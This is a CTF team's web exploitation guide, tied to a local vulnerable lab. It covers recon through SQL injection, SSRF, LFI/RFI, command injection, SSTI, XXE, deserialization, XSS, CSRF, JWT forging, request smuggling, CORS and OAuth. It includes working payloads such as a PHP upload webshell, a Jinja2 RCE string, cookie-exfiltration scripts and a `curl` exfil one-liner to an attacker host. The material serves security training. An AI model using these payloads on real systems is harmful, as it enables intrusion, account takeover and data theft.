# Web Exploitation Guide

**Owner:** Player 4 · everyone should manage the first 15 minutes of any web challenge.
**Verified examples:** every "Verified example" below was executed against the local lab [`scripts/labs/web-lab`](../scripts/labs/web-lab/) (42/42 PASS; see [RESULTS.md](../scripts/labs/web-lab/RESULTS.md)). Full code: `solves/sNN_*.py`; full output: `results/sNN.txt`.
```bash
cd scripts/labs/web-lab && pip install -r requirements.txt && python3 -m playwright install chromium
python3 run_all.py            # verify all 42      |  python3 run_all.py --serve   # practise against the lab
```
> ⚠️ Authorised targets only (CTF infrastructure, your own labs). The lab is intentionally vulnerable and binds to 127.0.0.1.

**Contents:** [Method](#first-15-minutes) · Recon [01](#01-website-structure-discovery)–[07](#07-cookie-and-session-analysis) · Injection & server-side [08](#08-sql-injection)–[23](#23-insecure-deserialization) · Client-side [10](#10-xss-core-method-and-contexts)–[14](#14-csrf) · Auth & access [24](#24-authentication-bypass)–[30](#30-race-conditions) · Advanced [31](#31-prototype-pollution)–[42](#42-web-cryptography-mistakes) · [Exercises](#practice-exercises)

## First 15 minutes
| Min | Action |
|---|---|
| 0–2 | Read the description; note URLs, whether source is given (read it first → [40](#40-source-code-review)), flag format |
| 2–5 | Browse every page with Burp recording |
| 5–7 | `robots.txt`, `sitemap.xml`, `/.git/HEAD`, `/.env`, view-source, JS files |
| 7–9 | Decode every cookie/token: `python3 scripts/web/http_inspector.py URL` |
| 9–12 | For every input send `'` `"` `{{7*7}}` `<b>x` `../` and compare responses: `scripts/web/response_analyzer.py` |
| 12–15 | Start content discovery in the background; go deep on the best hypothesis |

## Symptom → type
| You observe | Go to |
|---|---|
| `'` → 500/DB error, `''` → normal | [08 SQLi](#08-sql-injection) |
| `AND 1=1` ≠ `AND 1=2`, no errors | [09 Blind SQLi](#09-blind-sql-injection) |
| input echoed unescaped / stored / used by JS | [10](#10-xss-core-method-and-contexts) [11](#11-stored-xss) [12](#12-reflected-xss) [13](#13-dom-based-xss) |
| `{{7*7}}` → 49 | [21 SSTI](#21-server-side-template-injection) |
| `url=` / preview / webhook | [15 SSRF](#15-ssrf) |
| `?page=` / `?file=` (PHP) | [16 LFI](#16-local-file-inclusion) [17 RFI](#17-remote-file-inclusion) · `?download=` → [18](#18-path-traversal) |
| upload form | [19](#19-file-upload) · ping/lookup tool → [20](#20-command-injection) · XML body/SVG → [22](#22-xxe) |
| cookie `gASV` / `rO0AB` / `Tzo` | [23](#23-insecure-deserialization) · `eyJ..eyJ..sig` → [27 JWT](#27-jwt-vulnerabilities) · base64 JSON → [07](#07-cookie-and-session-analysis) |
| numeric IDs | [26 IDOR](#26-idor) · hidden admin UI → [25](#25-broken-access-control) · JSON login → [24](#24-authentication-bypass) |
| coupons, balances, "once only" | [30](#30-race-conditions) [39](#39-business-logic) |
| Node + merge/settings | [31](#31-prototype-pollution) · `/graphql` → [35](#35-graphql) · `ws://` → [36](#36-websockets) · "Login with…" → [37](#37-oauth) |
| `X-Cache`/`Age` headers | [33](#33-cache-poisoning) · proxy blocks a path → [32](#32-request-smuggling) · Origin reflected → [34](#34-cors-misconfiguration) |
| hex/base64 cookie, length % 16 == 0 | [42](#42-web-cryptography-mistakes) |

**Tools used below:** Burp Repeater, browser DevTools, curl, ffuf, Python `requests`, and the team scripts in [`scripts/web/`](../scripts/web/): `http_inspector.py`, `directory_enum_helper.py`, `response_analyzer.py`, `blind_extractor.py`, `jwt_inspector.py`, `source_mapper.py`, `git_dumper.py`. Install notes are in [fundamentals §6](fundamentals.md#6-core-tools-install-once).

---

## Recon

### 01. Website structure discovery
*Beginner.* **What:** map the site from what it publishes about itself, before guessing paths.
**Recognise:** "hidden", "robots", "not linked", "coming soon"; very few links.
**Workflow:** 1) `curl -si http://t/robots.txt` and visit every `Disallow` path (it's advice to crawlers, not protection). 2) `curl -s http://t/sitemap.xml`, `/.well-known/security.txt`. 3) `python3 scripts/web/source_mapper.py http://t/` (pages, forms, JS endpoints, comments). 4) Read banners with `curl -sI`: `Werkzeug` → Flask/Jinja, `Express` → Node, `PHP` → LFI/type juggling. 5) A 403 means the path exists → fuzz inside it ([02](#02-directory-and-file-discovery)).
**Verified example** (`s01_structure.py`): robots.txt listed `/staging-portal-7f3a/` (200, flag) and `/cgi-bin/` (404 decoy).
**Pitfalls:** decoy entries; trailing slash; vhosts (`ffuf -H 'Host: FUZZ.t'`); framework route manifests (Next.js `_buildManifest.js`, Spring `/actuator/mappings`).

### 02. Directory and file discovery
*Beginner.* **What:** wordlist + extensions + reading status codes.
**Recognise:** "backup", "forgot to delete"; 403 directories.
**Workflow:** 1) Calibrate: request a random path and note its status/size (soft-404s return 200). 2) `ffuf -u http://t/FUZZ/ -w common.txt -mc all -fc 404`. 3) Fuzz inside every 401/403/200 directory with `-e .bak,.old,.zip,.sql,.txt`. 4) Try backup variants of known files (`x.php.bak`, `.x.php.swp`, `x.php~`). 5) Or: `python3 scripts/web/directory_enum_helper.py http://t/ -w list.txt -x .bak --depth 2` (calibration, recursion and backup pass built in).
**Verified example** (`s02_dirs.py`; same result from the helper script): `/backup/` → **403** (exists) → `/backup/db.sql.bak` → 200 with the flag.
**Pitfalls:** treating 403 as a dead end; no extensions; unfiltered soft-404s; rate limits. Status codes: 401/403/405 = exists, 301 = directory, 500 = your input reached code.

### 03. Source-code inspection (client-side)
*Beginner.* **What:** read what the server sends, not what the browser shows.
**Recognise:** "inspect", "look closer"; an almost empty page.
**Workflow:** 1) `Ctrl+U` on every page; look for `<!--`, `display:none`, `type="hidden"`, `<meta`, `data-`. 2) Open every linked CSS/JS file. 3) Compare view-source with the DevTools DOM (JS may add or remove nodes). 4) `http_inspector.py URL` lists comments, hidden inputs, forms and flag-like strings.
**Verified example** (`s03_source.py`): `/about` contained a comment with QA credentials `qa:qa-pass-2026` and a `display:none` div holding the flag.
**Pitfalls:** decoy flags; reading only the Elements tab; forgetting linked files and error pages.

### 04. JavaScript analysis
*Beginner→Intermediate.* **What:** recover endpoints, keys and client-side checks from JS.
**Recognise:** `_0x` variable names, `atob`, `fromCharCode`, "only our app can call this", minified bundles, `sourceMappingURL`.
**Workflow:** 1) List scripts (`source_mapper.py`); check for `.map` files (original source). 2) Pretty-print and grep `fetch|api|key|secret|token|atob|fromCharCode|eval`. 3) Decode literals statically (reverse, base64, char codes) with `scripts/shared/encoding_detector.py`. 4) Rebuild the exact request, **including custom headers**. 5) For convoluted logic, run only the isolated function in `node`, or set a DevTools breakpoint.
**Verified example** (`s04_js.py`): the string `==wZ1JWZk9Cbh5mclRnbp9SawF2L` reversed and base64-decoded to `/api/internal/debug`; `fromCharCode(100,98,103,…)` = `dbg-2026`. Sending `X-Debug-Key: dbg-2026` returned the flag.
**Pitfalls:** running the whole bundle; reading vendor code; forgetting headers the JS adds.

### 05. API discovery
*Beginner→Intermediate.* **What:** find every endpoint and version, including undocumented ones.
**Recognise:** JSON responses, `/api/`, "v2", "beta", "fully documented".
**Workflow:** 1) Spec paths: `/openapi.json`, `/swagger.json`, `/docs`, `/v2/api-docs`. 2) Call every documented endpoint and read the responses for `versions`, `links`, `debug`. 3) Walk versions (`v0 v2 beta internal`) and request each version root. 4) Try every method (`OPTIONS` → `Allow`; 405 means the path exists). 5) Fuzz with an API wordlist; then check authorization per endpoint ([26](#26-idor), [38](#38-api-authorization-flaws)).
**Verified example** (`s05_api.py`): `/api/v1/status` leaked `"supported_versions":["v1","v2-beta"]`; `/api/v2-beta/` listed `admin/export`, which returned the flag without authentication.
**Pitfalls:** treating the spec as the full inventory; testing GET only; missing `Content-Type: application/json`.

### 06. HTTP request and response analysis
*Beginner.* **What:** satisfy hidden conditions on method, headers or client IP.
**Recognise:** "internal only", "our browser", "wrong method"; 403/405/418 with descriptive text; `Vary:` and `Allow:` headers.
**Workflow:** 1) `curl -i URL` and read **every** header. 2) Turn hints into tests, one variable at a time: IP headers (`X-Forwarded-For`, `X-Real-IP`, `True-Client-IP`), `User-Agent`, `Referer`. 3) `curl -i -X OPTIONS URL` → `Allow`; try every method listed, including custom ones. 4) Iterate: multi-gate challenges reveal the next condition.
**Verified example** (`s06_http.py`): 403 "internal network (10.0.0.0/8)" + `Vary: X-Forwarded-For` → `X-Forwarded-For: 10.0.0.5` → 200 → `OPTIONS` showed `Allow: GET, OPTIONS, DEBUG` → a `DEBUG` request returned the flag.
**Pitfalls:** browser-only testing (browsers can't send custom verbs); changing several things at once.

### 07. Cookie and session analysis
*Beginner→Intermediate.* **What:** identify what a token is, then read, modify or forge it.
**Recognise (by prefix):** random hex = server-side ID · `eyJ` without dots = base64 JSON · `eyJ..eyJ..sig` = [JWT](#27-jwt-vulnerabilities) · `.eJ`/`eyJ...XXX.YYY` = Flask signed · `gASV` = pickle, `rO0AB` = Java, `Tzo`/`O:4:` = PHP ([23](#23-insecure-deserialization)) · decoded length % 16 == 0 = AES ([42](#42-web-cryptography-mistakes)).
**Workflow:** 1) `http_inspector.py URL` (shows attributes and auto-decodes values). 2) URL-decode, then base64/hex-decode. 3) No signature? Change one field (`"is_admin": true`), re-encode the same way, resend. 4) Signed? Test whether the signature is even checked; crack the key (`flask-unsign --unsign --cookie "$C" --wordlist rockyou.txt`); look for leaked keys ([41](#41-deployment-misconfiguration)).
**Verified example** (`s07_cookie.py`): `eyJ1c2VyIjog...` = `{"user": "guest", "is_admin": false}`, unsigned. Setting `true` gave the admin flag.
**Pitfalls:** URL-encoding (`%3D`); JSON `true` vs `"true"`; duplicate cookie names on different paths.

---

## Injection and server-side

### 08. SQL injection
*Beginner→Intermediate.* **What:** input concatenated into SQL; results come back in the page (UNION) or in errors.
**Recognise:** `'` → 500/DB error **and** `''` → normal (the key test). Typical inputs: search, `?id=`, login, sort, JSON fields, headers that get logged.
**Workflow:** 1) Baseline, then `'` and `''`. 2) Find a working comment (`-- -`, `#` → `%23`). 3) Column count: `x' UNION SELECT NULL,NULL,...-- -` until no error (or `ORDER BY n`). 4) Find displayed columns (`'a','b','c'`). 5) Fingerprint: `sqlite_version()` / `@@version` / `version()`. 6) Tables: SQLite `sqlite_master`; others `information_schema.tables/columns`. 7) Dump (`group_concat` if one row is shown). No output at all → [09](#09-blind-sql-injection).
**Verified example** (`s08_sqli.py`): `'` → `unrecognized token` with the full query echoed; 3 columns; `UNION SELECT 1,name,sql FROM sqlite_master` showed table `secrets`; `UNION SELECT id,flag,NULL FROM secrets` gave the flag.
**Pitfalls & variants:** URL-encode `#`/spaces; use `NULL` for unknown types; a `LIMIT 1` can hide your row (make the original return nothing). Login bypass: `admin'-- -`. NoSQL: `{"password":{"$ne":null}}`, forms `password[$ne]=x`. Automate only after understanding: `sqlmap -u URL -p q --batch`.

### 09. Blind SQL injection
*Intermediate.* **What:** only a yes/no difference (or a delay) leaks. Extract data bit by bit.
**Recognise:** yes/no features ("username available"); `known' AND 1=1-- -` ≠ `known' AND 1=2-- -`; no errors shown.
**Workflow:** 1) Find a *stable* TRUE marker. 2) Anchor on a value that exists. 3) Calibrate an oracle function `truth(cond)`. 4) Guess or extract table names. 5) Find the length, then binary-search each character: `unicode(substr((SELECT secret FROM vault),i,1))>mid` (MySQL/Postgres: `ascii`). 6) No boolean difference? Time-based: `IF(cond,SLEEP(2),0)` (MySQL), `pg_sleep` (Postgres); measure baseline noise first.
**Verified example** (`s09_blind.py`): oracle `"available": false`; length 23; flag extracted in **155 requests** (~7 per character). Same with the team script:
`python3 scripts/web/blind_extractor.py "http://t/blind/check?username=admin' AND ({COND})-- -" --expr "(SELECT secret FROM vault)" --true-if-contains '"available":false'`
**Pitfalls:** non-existent anchor value; SUBSTR is 1-indexed; length-based markers that vary; timing jitter.

### 15. SSRF
*Intermediate.* **What:** the server fetches a URL you supply. Make it reach internal services.
**Recognise:** `url=`, `webhook=`, `image_url=`, "link preview", "import from URL"; errors like `ConnectionError` (proof it fetched).
**Workflow:** 1) Prove it fetches (receiver, or a `.invalid` host → network error). 2) Check allowed schemes (`file://`, `gopher://`). 3) Try `127.0.0.1`, `localhost`, `169.254.169.254`. 4) Blocked? Alternate spellings: `127.1`, `2130706433`, `0x7f000001`, `017700000001`, `[::1]`, `localtest.me`, or a 302 redirect from your server. 5) Remember the **port**; walk the internal service.
**Verified example** (`s15_ssrf.py`): `127.0.0.1` and `localhost` blocked; `127.1`, `2130706433`, `0x7f000001` and `017700000001` all worked (`127.0.0.2` failed, because the service binds to 127.0.0.1 only). `/latest/meta-data/iam/security-credentials/web-role` held the flag.
**Advanced:** gopher→Redis (Gopherus), PDF renderers fetching `file://`, DNS rebinding, parser differentials (`http://a@127.0.0.1/`).

### 16. Local file inclusion
*Beginner→Intermediate.* **What:** PHP `include($_GET['page'].'.php')`: included PHP *executes*, so read source via wrappers.
**Recognise:** PHP plus `?page=`/`?file=`/`?lang=`; `?page=config` returns an **empty** page (code ran) instead of source.
**Workflow:** 1) `?page=php://filter/convert.base64-encode/resource=index` → base64-decode → follow its includes (`config`, `db`). 2) No suffix appended? `../../../../etc/passwd`. 3) RCE ladder: `data://` / `php://input` (needs `allow_url_include`) → include an uploaded file ([19](#19-file-upload)) → log poisoning → php://filter chains.
**Verified example** (`s16_lfi.py`, PHP 8.3): `page=config` → empty 200; `php://filter/convert.base64-encode/resource=config` → `$db_pass = 'FLAG{…}'`.
**Pitfalls:** `.php` suffix (`/etc/passwd` won't work); `resource=` paths are relative to the including script.

### 17. Remote file inclusion
*Intermediate.* **What:** include accepts a URL (`allow_url_include=On`), so the server runs **your** code.
**Workflow:** 1) Host `probe.txt` = `<?php echo 'RFI-'.(7*6); ?>` (serve as **.txt**). `RFI-42` means it executed. 2) Recon payload: `getcwd()`, `$_SERVER['SCRIPT_FILENAME']`, `scandir(...)`. 3) Read the flag with absolute paths or `system()`.
**Verified example** (`s17_rfi.py`): the recon showed `__DIR__` = **the attacker URL**, not the victim folder. A payload using `__DIR__` failed (our first attempt); `dirname($_SERVER['SCRIPT_FILENAME']).'/rfi_flag.txt'` worked.
**Pitfalls:** serving `.php` from your own PHP server (it runs there); an appended `.php` (end your URL with `?`); outbound traffic blocked.

### 18. Path traversal
*Beginner→Intermediate.* **What:** a file name joined to a base directory without a containment check; `../` escapes (read, not execute).
**Workflow:** 1) `../../../../etc/passwd`, absolute `/etc/passwd`. 2) 404? Characterise the filter with a request whose outcome you can predict. 3) Bypass: `....//` (single-pass strip), `..%2f`, `%252e%252e%252f`, `..\`. 4) Targets: `/proc/self/cwd/app.py`, `/proc/self/environ`, `.env`, the flag path from source.
**Verified example** (`s18_traversal.py`): `..././downloads/report.txt` → 200 proved "strip `../` once"; `....//....//secret/traversal_flag.txt` gave the flag.
**Pitfalls:** clients normalise `../` in paths (`curl --path-as-is`); Python `os.path.join(base, "/abs")` drops the base; double-encoding.

### 19. File upload
*Beginner→Intermediate.* **What:** store a file the server will execute, render or parse.
**Workflow:** 1) Upload a legitimate file and find its URL. 2) **Map the checks one variable at a time** (extension? client `Content-Type`? magic bytes? re-encoding?). 3) Try executable extensions the filter missed (`.phtml .php5 .phar .PHP`), and **fetch** each one. 4) Nothing executes: `.htaccess` (`AddType application/x-httpd-php .png`), LFI include of the image, SVG → XSS, SVG/DOCX → XXE.
**Verified example** (`s19_upload.py`): `.php` blocked; `text/plain` blocked; `.txt` + `image/png` accepted, so MIME was the only content check. `shell.phtml` + `image/png` uploaded and executed.
**Payloads:** `curl -F 'avatar=@x;filename=s.phtml;type=image/png' URL` · `GIF89a;<?php system($_GET['c']);?>`.

### 20. Command injection
*Beginner.* **What:** input reaches a shell (`system`, `shell=True`).
**Workflow:** 1) Baseline (`localhost`). 2) Separators: `;` `&&` `||` `|` `&` `` ` `` `$()` and **newline `%0a`**. 3) Map the blacklist from error messages. 4) `id`, `ls`, `cat flag*`. 5) Blind: `sleep 5`, or `curl http://R/$(id|base64 -w0)`.
**Verified example** (`s20_cmdi.py`): `; & | `` ` `` $` were all blocked; `x%0aid` → `uid=0(root)`; `x%0acat flag.txt` gave the flag.
**Bypasses:** spaces → `${IFS}` or `<`; keywords → `c''at`, `/???/c?t`. Argument injection when only flags are controllable (`--output`, `tar --checkpoint-action`).

### 21. Server-side template injection
*Intermediate.* **What:** input becomes template *source* and is evaluated on the server.
**Workflow:** 1) `{{7*7}}` → 49? 2) Fingerprint: `{{7*'7'}}` = 7777777 → Jinja2, 49 → Twig; `${7*7}` → Freemarker; `<%= 7*7 %>` → ERB. 3) Cheap wins: `{{config}}` (Flask `SECRET_KEY`). 4) RCE: Jinja2 `{{cycler.__init__.__globals__.os.popen('id').read()}}` · Twig `{{['id']|filter('system')}}`.
**Verified example** (`s21_ssti.py`): `{{7*7}}` → 49; `{{7*'7'}}` → 7777777; `config.__class__` → `flask.config.Config`; the `cycler` payload ran `cat secret/ssti_flag.txt`.
**Pitfalls:** XSS (`<b>` renders) is not SSTI; URL-encode `{}'+`; filtered `_` → `|attr("\x5f\x5fclass\x5f\x5f")`.

### 22. XXE
*Intermediate.* **What:** the XML parser resolves external entities → file read / SSRF.
**Recognise:** `Content-Type: application/xml`, SOAP, SVG/DOCX/XLSX uploads, "import XML". Try switching JSON endpoints to XML.
**Workflow:** 1) Find which element is echoed. 2) Internal-entity test (`<!ENTITY t "x">` → `&t;`). 3) `<!DOCTYPE d [<!ENTITY x SYSTEM "file:///etc/hostname">]>`. 4) Special characters → PHP `php://filter/convert.base64-encode/resource=`. 5) No reflection → out-of-band DTD on your server. 6) Can't control the DOCTYPE → XInclude.
**Verified example** (`s22_xxe.py`): the internal entity expanded; `file:///etc/hostname` → `vm`; the flag file was read. Parser had `no_network=True`: `http://` entities were refused but `file://` still worked.

### 23. Insecure deserialization
*Intermediate→Advanced.* **What:** untrusted bytes turned back into objects; magic methods run code.
**Recognise:** pickle `gASV` (`\x80\x04`), Java `rO0AB`, PHP `Tzo`/`O:4:"User"`, .NET `AAEAAAD/////`.
**Workflow:** 1) Decode and identify the format. 2) Inspect **safely**: `pickletools.dis` (never `pickle.loads` it yourself). 3) Field tampering first. 4) Python RCE: a class whose `__reduce__` returns `(subprocess.check_output, (['cat','/flag'],))`. PHP: POP chain / `phpggc`; Java: `ysoserial`. 5) Blind → `curl` exfil.
**Verified example** (`s23_pickle.py`): cookie `gASV…` = pickle protocol 4 (`routes.injection.Prefs`); the `__reduce__` payload returned `theme=b'FLAG{…}'`.

---

## Client-side (admin-bot challenges)
In CTFs a "report to admin" bot visits your URL with privileged cookies. The lab bot is a real headless Chrome (`/bot/visit?demo=NN&url=…`); the attacker box on `:5001` hosts pages (`POST /page/<path>`) and collects data (`/collect`, `/log`).

### 10. XSS: core method and contexts
*Beginner→Intermediate.* **What:** run your JS in the victim's browser in the target origin. Choosing a payload depends on the **context**.
**Workflow:** 1) Probe with ``zq1<>"'` ``, then read the raw response at the marker. 2) Pick a payload for the context: body `<img src=x onerror=…>` · quoted attribute `" autofocus onfocus="…" x="` · JS string `";…;//` · href `javascript:…` · `<textarea>` → close it first. 3) Prefer **auto-firing** payloads (bots don't click). 4) Exfiltrate: `fetch('R?c='+encodeURIComponent(document.cookie))`; with HttpOnly cookies, `fetch('/admin')` and post the HTML instead. 5) Report to the bot; nothing arrives → test in your own browser (CSP? syntax? mixed content?).
**Verified example** (`s10_xss_context.py`): `<>` were encoded but `"` survived inside `value="…"` → `" autofocus onfocus="fetch(…)" x="` → bot cookie `admin_token=FLAG{…}` arrived.
**Advanced:** CSP bypass via JSONP/uploads on `'self'`, missing `base-uri`; filter tricks ``alert`1` ``, `<svg/onload=…>`, entities inside attributes; dangling markup.

### 11. Stored XSS
*Beginner.* **Recognise:** content you create is viewed by the admin (guestbook, ticket, profile, filename).
**Workflow:** 1) Store `<b>zq1</b>` and view the raw output on **every** page that renders it. 2) Store an auto-firing exfil payload. 3) Trigger the bot. 4) Unknown admin view → blind payload posting `location.href` + DOM.
**Verified example** (`s11_stored_xss.py`): `<b>zq1</b>` rendered raw; `<script>new Image().src='R?c='+…</script>` sent the bot's cookie.
**Pitfalls:** the bot visits before you store; your view is escaped but the admin view isn't (or the reverse); length limits → `<script src=//R/x.js>`.

### 12. Reflected XSS
*Beginner.* **Recognise:** a parameter echoed in view-source; "we filter scripts".
**Workflow:** 1) Find the reflection and context. 2) Map the filter feature by feature (`<b>`, `<script>`, case, events, `javascript:`). 3) Build from what's allowed; `quote()` the whole payload into the URL. 4) Send the URL to the bot.
**Verified example** (`s12_reflected_xss.py`): `<script>` was stripped (case-sensitive); `<img src=x onerror=…>` survived unchanged → bot cookie captured.
**Pitfalls:** unencoded `#`/`&`/`+`; POST-only reflection (use an auto-submit form).

### 13. DOM-based XSS
*Intermediate.* **What:** page JS moves a **source** (`location.hash/search`, `postMessage`, `window.name`) into a **sink** (`innerHTML`, `document.write`, `eval`, `location`).
**Workflow:** 1) grep JS for sinks; trace back to sources. 2) Canary `#zq1<b>x` and inspect the DOM (not view-source). 3) Payload per sink: `innerHTML` ignores `<script>` → `<img src=x onerror=…>`; `eval` → plain JS; `location` → `javascript:`. 4) Send the URL to the bot. Burp's DOM Invader automates source→sink tracing.
**Verified example** (`s13_dom_xss.py`): `location.hash` → `innerHTML`; `#<img src=x onerror=fetch(…)>` → cookie captured (the fragment never reached the server).

### 14. CSRF
*Intermediate.* **What:** your page makes the victim's browser send an authenticated state change. You can't read the response.
**Key rule:** SameSite=Lax (Chrome's default) blocks cookies on cross-**site** POSTs, but **site ≠ origin**: `localhost:5001` → `localhost:5000`, or a sibling subdomain, is *same-site*. Cross-site under Lax only top-level GET navigations carry cookies.
**Workflow:** 1) Capture the action. 2) Remove or alter the token; switch the method. 3) Read SameSite and work out where your page will be hosted. 4) PoC: auto-submit form (POST) or `location=` (GET); JSON → `enctype=text/plain` trick. 5) Host it, then send it to the bot, then verify the effect.
**Verified example** (`s14_csrf.py`): an auto-submitting form on `localhost:5001` moved 1000 credits from admin to attacker (same-site, so the Lax cookie was sent).

---

## Authentication and access control

### 24. Authentication bypass
*Beginner→Intermediate.* **Try in order:** SQLi `admin'-- -` → default/leaked credentials → JSON type confusion (`null`, `true`, `0`, `[]`, `{}`) → NoSQL `{"$ne":null}` / `password[$ne]=x` → PHP `strcmp` (`password[]=x`) and magic hashes (`0e…`) → multi-step flow skipping (OTP step) → client-side response manipulation.
**Verified example** (`s24_authbypass.py`): the admin "SSO-only" account stores `None`; JSON `{"password": null}` → `None == None` → admin flag. `true/0/[]/{}/""` all failed.
**Pitfalls:** forms can't send `null` (send JSON yourself); ignoring hint words like "SSO", "legacy", "no password".

### 25. Broken access control
*Beginner.* **What:** the endpoint checks *login* but not *role*; the admin link is only hidden in the UI.
**Workflow:** 1) Harvest admin paths (JS, robots, spec, naming). 2) Request each as a user **and** anonymously; read 302 bodies (`allow_redirects=False`). 3) Variants: other methods, `/ADMIN`, `/admin/`, `/admin;/`, `X-Original-URL: /admin`, `?role=admin`.
**Verified example** (`s25_bac.py`): `/bac/admin/report` returned the flag to a normal user (401 without a session, so only login was checked).

### 26. IDOR
*Beginner.* **What:** object fetched by ID with no ownership check (OWASP API1 BOLA).
**Workflow:** 1) Note your own IDs (two accounts is ideal). 2) Request others' IDs with your token; decode encoded IDs (base64/md5 of integers). 3) Enumerate a range and filter by `owner != me`. 4) Test PUT/DELETE too. 5) UUIDs: search other responses for leaked IDs.
**Verified example** (`s26_idor.py`): Alice owns note 7; notes 1–2 (admin) were readable with her token; note 1 held the flag.
**Variants:** `?id=7&id=1`, `{"id":[1]}`, GraphQL `node(id:)`.

### 27. JWT vulnerabilities
*Intermediate.* **Order:** decode → signature checked at all? → `alg:none` (+ case variants) → crack an HS256 secret offline → RS256→HS256 confusion with the public key → `kid` traversal/SQLi, `jku`/`x5u`/`jwk` injection → claim logic (`exp`, `aud`).
**Verified example** (`s27_jwt.py`; also with the team script): `alg=none` was rejected (`InvalidAlgorithmError`); the secret `sunshine` was cracked from a wordlist; a re-signed `role=admin` token was accepted.
```bash
python3 scripts/web/jwt_inspector.py decode "$T"
python3 scripts/web/jwt_inspector.py crack "$T" -w rockyou.txt        # big lists: hashcat -m 16500
python3 scripts/web/jwt_inspector.py forge "$T" --set role=admin --secret sunshine
```
**Pitfalls:** base64url vs base64; update `exp`; sign exactly the bytes you send.

### 28. Session fixation
*Intermediate.* **Key test:** is the session ID the **same before and after login**, and does the server accept IDs you invent?
**Workflow:** plant your ID on the victim (URL parameter, cookie injection, sibling subdomain) → the victim logs in → you reuse the ID.
**Verified example** (`s28_fixation.py`): `?sid=attacker-chosen-123` was adopted; after the victim's login the ID was unchanged; the attacker read the admin profile.

### 29. Password reset weaknesses
*Intermediate.* **Families:** predictable token (md5 of email+time); Host-header poisoning (`Host: attacker` → the emailed link points to you); token not bound to the account; token leaked in a response; brute-forceable OTP; `email=a&email=b`.
**Verified example** (`s29_reset.py`): token = `md5(email + unix_time)`. We requested a reset for admin and tried the 5 seconds around our clock; the 3rd guess matched → new password → flag.
**Pitfalls:** clock skew (use the `Date` header); concatenation format; burning single-use tokens.

### 30. Race conditions
*Intermediate.* **What:** a check-then-act gap; parallel requests all pass the check.
**Workflow:** 1) Confirm the normal limit. 2) Reset state. 3) Fire 10–20 requests released together (Python `threading.Barrier`, or Burp "send group in parallel" / single-packet attack). 4) Count the successes and spend the gain.
**Verified example** (`s30_race.py`): a single-use coupon was redeemed 10/10 times in parallel (sequentially, the 2nd was refused) → balance ≥ 50 → flag.
**Pitfalls:** a `for` loop isn't parallel; single-threaded servers can't race.

---

## Advanced

### 31. Prototype pollution
*Intermediate→Advanced.* **What:** an unsafe recursive merge copies `__proto__` keys onto `Object.prototype`, so every object "has" the property.
**Workflow:** 1) Find a merge point (settings/profile JSON) and a sink (a check on a never-set property, or a library gadget). 2) `{"__proto__":{"isAdmin":true}}`; filtered → `{"constructor":{"prototype":{…}}}`; query strings: `?__proto__[x]=1`. 3) Safe detection on Express: `{"__proto__":{"json spaces":10}}`.
**Verified example** (`s31_proto.py`, Node 22): `isAdmin` set directly was rejected; `__proto__` pollution made `/api/admin` return the flag. **Lesson:** our first attempt failed because an earlier *own* property `isAdmin:false` shadowed the polluted prototype.
**Advanced:** EJS `outputFunctionName` and `child_process` env gadgets → RCE.

### 32. Request smuggling
*Advanced.* **What:** front-end and back-end disagree on where a request ends (CL.TE / TE.CL / TE.TE), so a smuggled prefix is glued onto the next request.
**Workflow:** 1) Confirm the front-end block (e.g. `/admin` → 403). 2) CL.TE probe. 3) Raw-socket attack: `Content-Length` covers `0\r\n\r\nGET /admin HTTP/1.1\r\nX-Ignore: `, plus `Transfer-Encoding: chunked`. 4) Send a normal follow-up request; read its response.
**Verified example** (`s32_smuggling.py`, purpose-built CL.TE pair): the direct `/admin` request got 403 from the front-end; after the attack request, the follow-up `GET /` returned the admin panel with the flag.
**Pitfalls:** high-level clients normalise headers (use raw sockets, or Burp with auto Content-Length off); compute CL in code; connection pools.

### 33. Cache poisoning
*Advanced.* **What:** an unkeyed header (e.g. `X-Forwarded-Host`) changes a cached response that everyone then receives.
**Workflow:** 1) Confirm caching (MISS→HIT). 2) Use a cache buster `?cb=…` while testing. 3) Find unkeyed reflected headers (Burp Param Miner). 4) Host the payload at the **exact path** the page appends. 5) Poison the real key: re-send until you get a **MISS** (entry expired). 6) Let the victim load it.
**Verified example** (`s33_cache.py`): `X-Forwarded-Host` was reflected into `<script src>` and unkeyed. Ten attempts hit the cached clean copy; the 11th (after the 10 s TTL) was a MISS and stored our version; the bot's cookie arrived. Both lessons came from real failures while building this: you only poison on a MISS, and you must mirror the appended path.

### 34. CORS misconfiguration
*Intermediate.* **Exploitable when:** `Access-Control-Allow-Origin` reflects an arbitrary (or bypassable) Origin **and** `Access-Control-Allow-Credentials: true`. `*` with credentials is not exploitable.
**Workflow:** probe `Origin: http://evil.example`, `null` and suffix tricks → check SameSite (your page must get the cookie sent) → PoC `fetch(api,{credentials:'include'}).then(r=>r.text()).then(t=>fetch(R,{method:'POST',body:t}))` → bot.
**Verified example** (`s34_cors.py`): the origin was reflected with credentials; a page on `localhost:5001` read the admin's API key.

### 35. GraphQL
*Intermediate.* **Workflow:** introspection `{__schema{queryType{fields{name args{name}}}}}` → list sensitive fields/queries/mutations → request hidden fields and other IDs → test mutations; introspection off → error suggestions / `clairvoyance`; aliases batch many queries in one request.
**Verified example** (`s35_graphql.py`): the UI asked `me{id username}`; introspection revealed `user(id:)` and the field `internalNote`; `user(id:1){internalNote}` returned the flag.

### 36. WebSockets
*Intermediate.* **What:** message handlers skip the authorization done on HTTP; the handshake may allow cross-site hijacking (CSWSH, no Origin check).
**Workflow:** learn the protocol (DevTools → WS frames) → send an unknown action (servers list valid ones) → request other rooms/IDs/admin actions → test injection in stored messages → CSWSH page if Origin isn't checked.
**Verified example** (`s36_websocket.py`): an unknown action listed `history`, `say`; `{"action":"history","room":"admins"}` returned the deploy key.

### 37. OAuth
*Advanced.* **Look for:** loose `redirect_uri` checks (prefix, host-only, port or path free, open-redirect chaining), missing `state`, codes not single-use or not bound to the client, missing PKCE.
**Workflow:** record the full flow → probe `redirect_uri` variants **with your own account** and `allow_redirects=False` → send the victim a link that leaks their code to you → redeem it at the real client callback.
**Verified example** (`s37_oauth.py`): only the hostname was checked; `redirect_uri=http://localhost:5001/collect` leaked the admin's code; redeeming it logged us in as admin.

### 38. API authorization flaws
*Intermediate.* **What:** OWASP API3 (mass assignment / excessive data exposure) and API5 (admin functions available to users). API1 is [26](#26-idor).
**Workflow:** read every response for field names (the update response often echoes `role`) → send one privileged field per request (`role`, `is_admin`, `credits`, `owner_id`) → re-test the privileged endpoint → also try registration and `$set` (Mongo).
**Verified example** (`s38_massassign.py`): `PATCH /users/me {"email":…}` echoed `role: user`; `{"role":"admin"}` was accepted → admin stats → flag. (The team's CNCC-2026 *IndigoNotes* solve combined NoSQLi with mass assignment; its record is still to be written.)

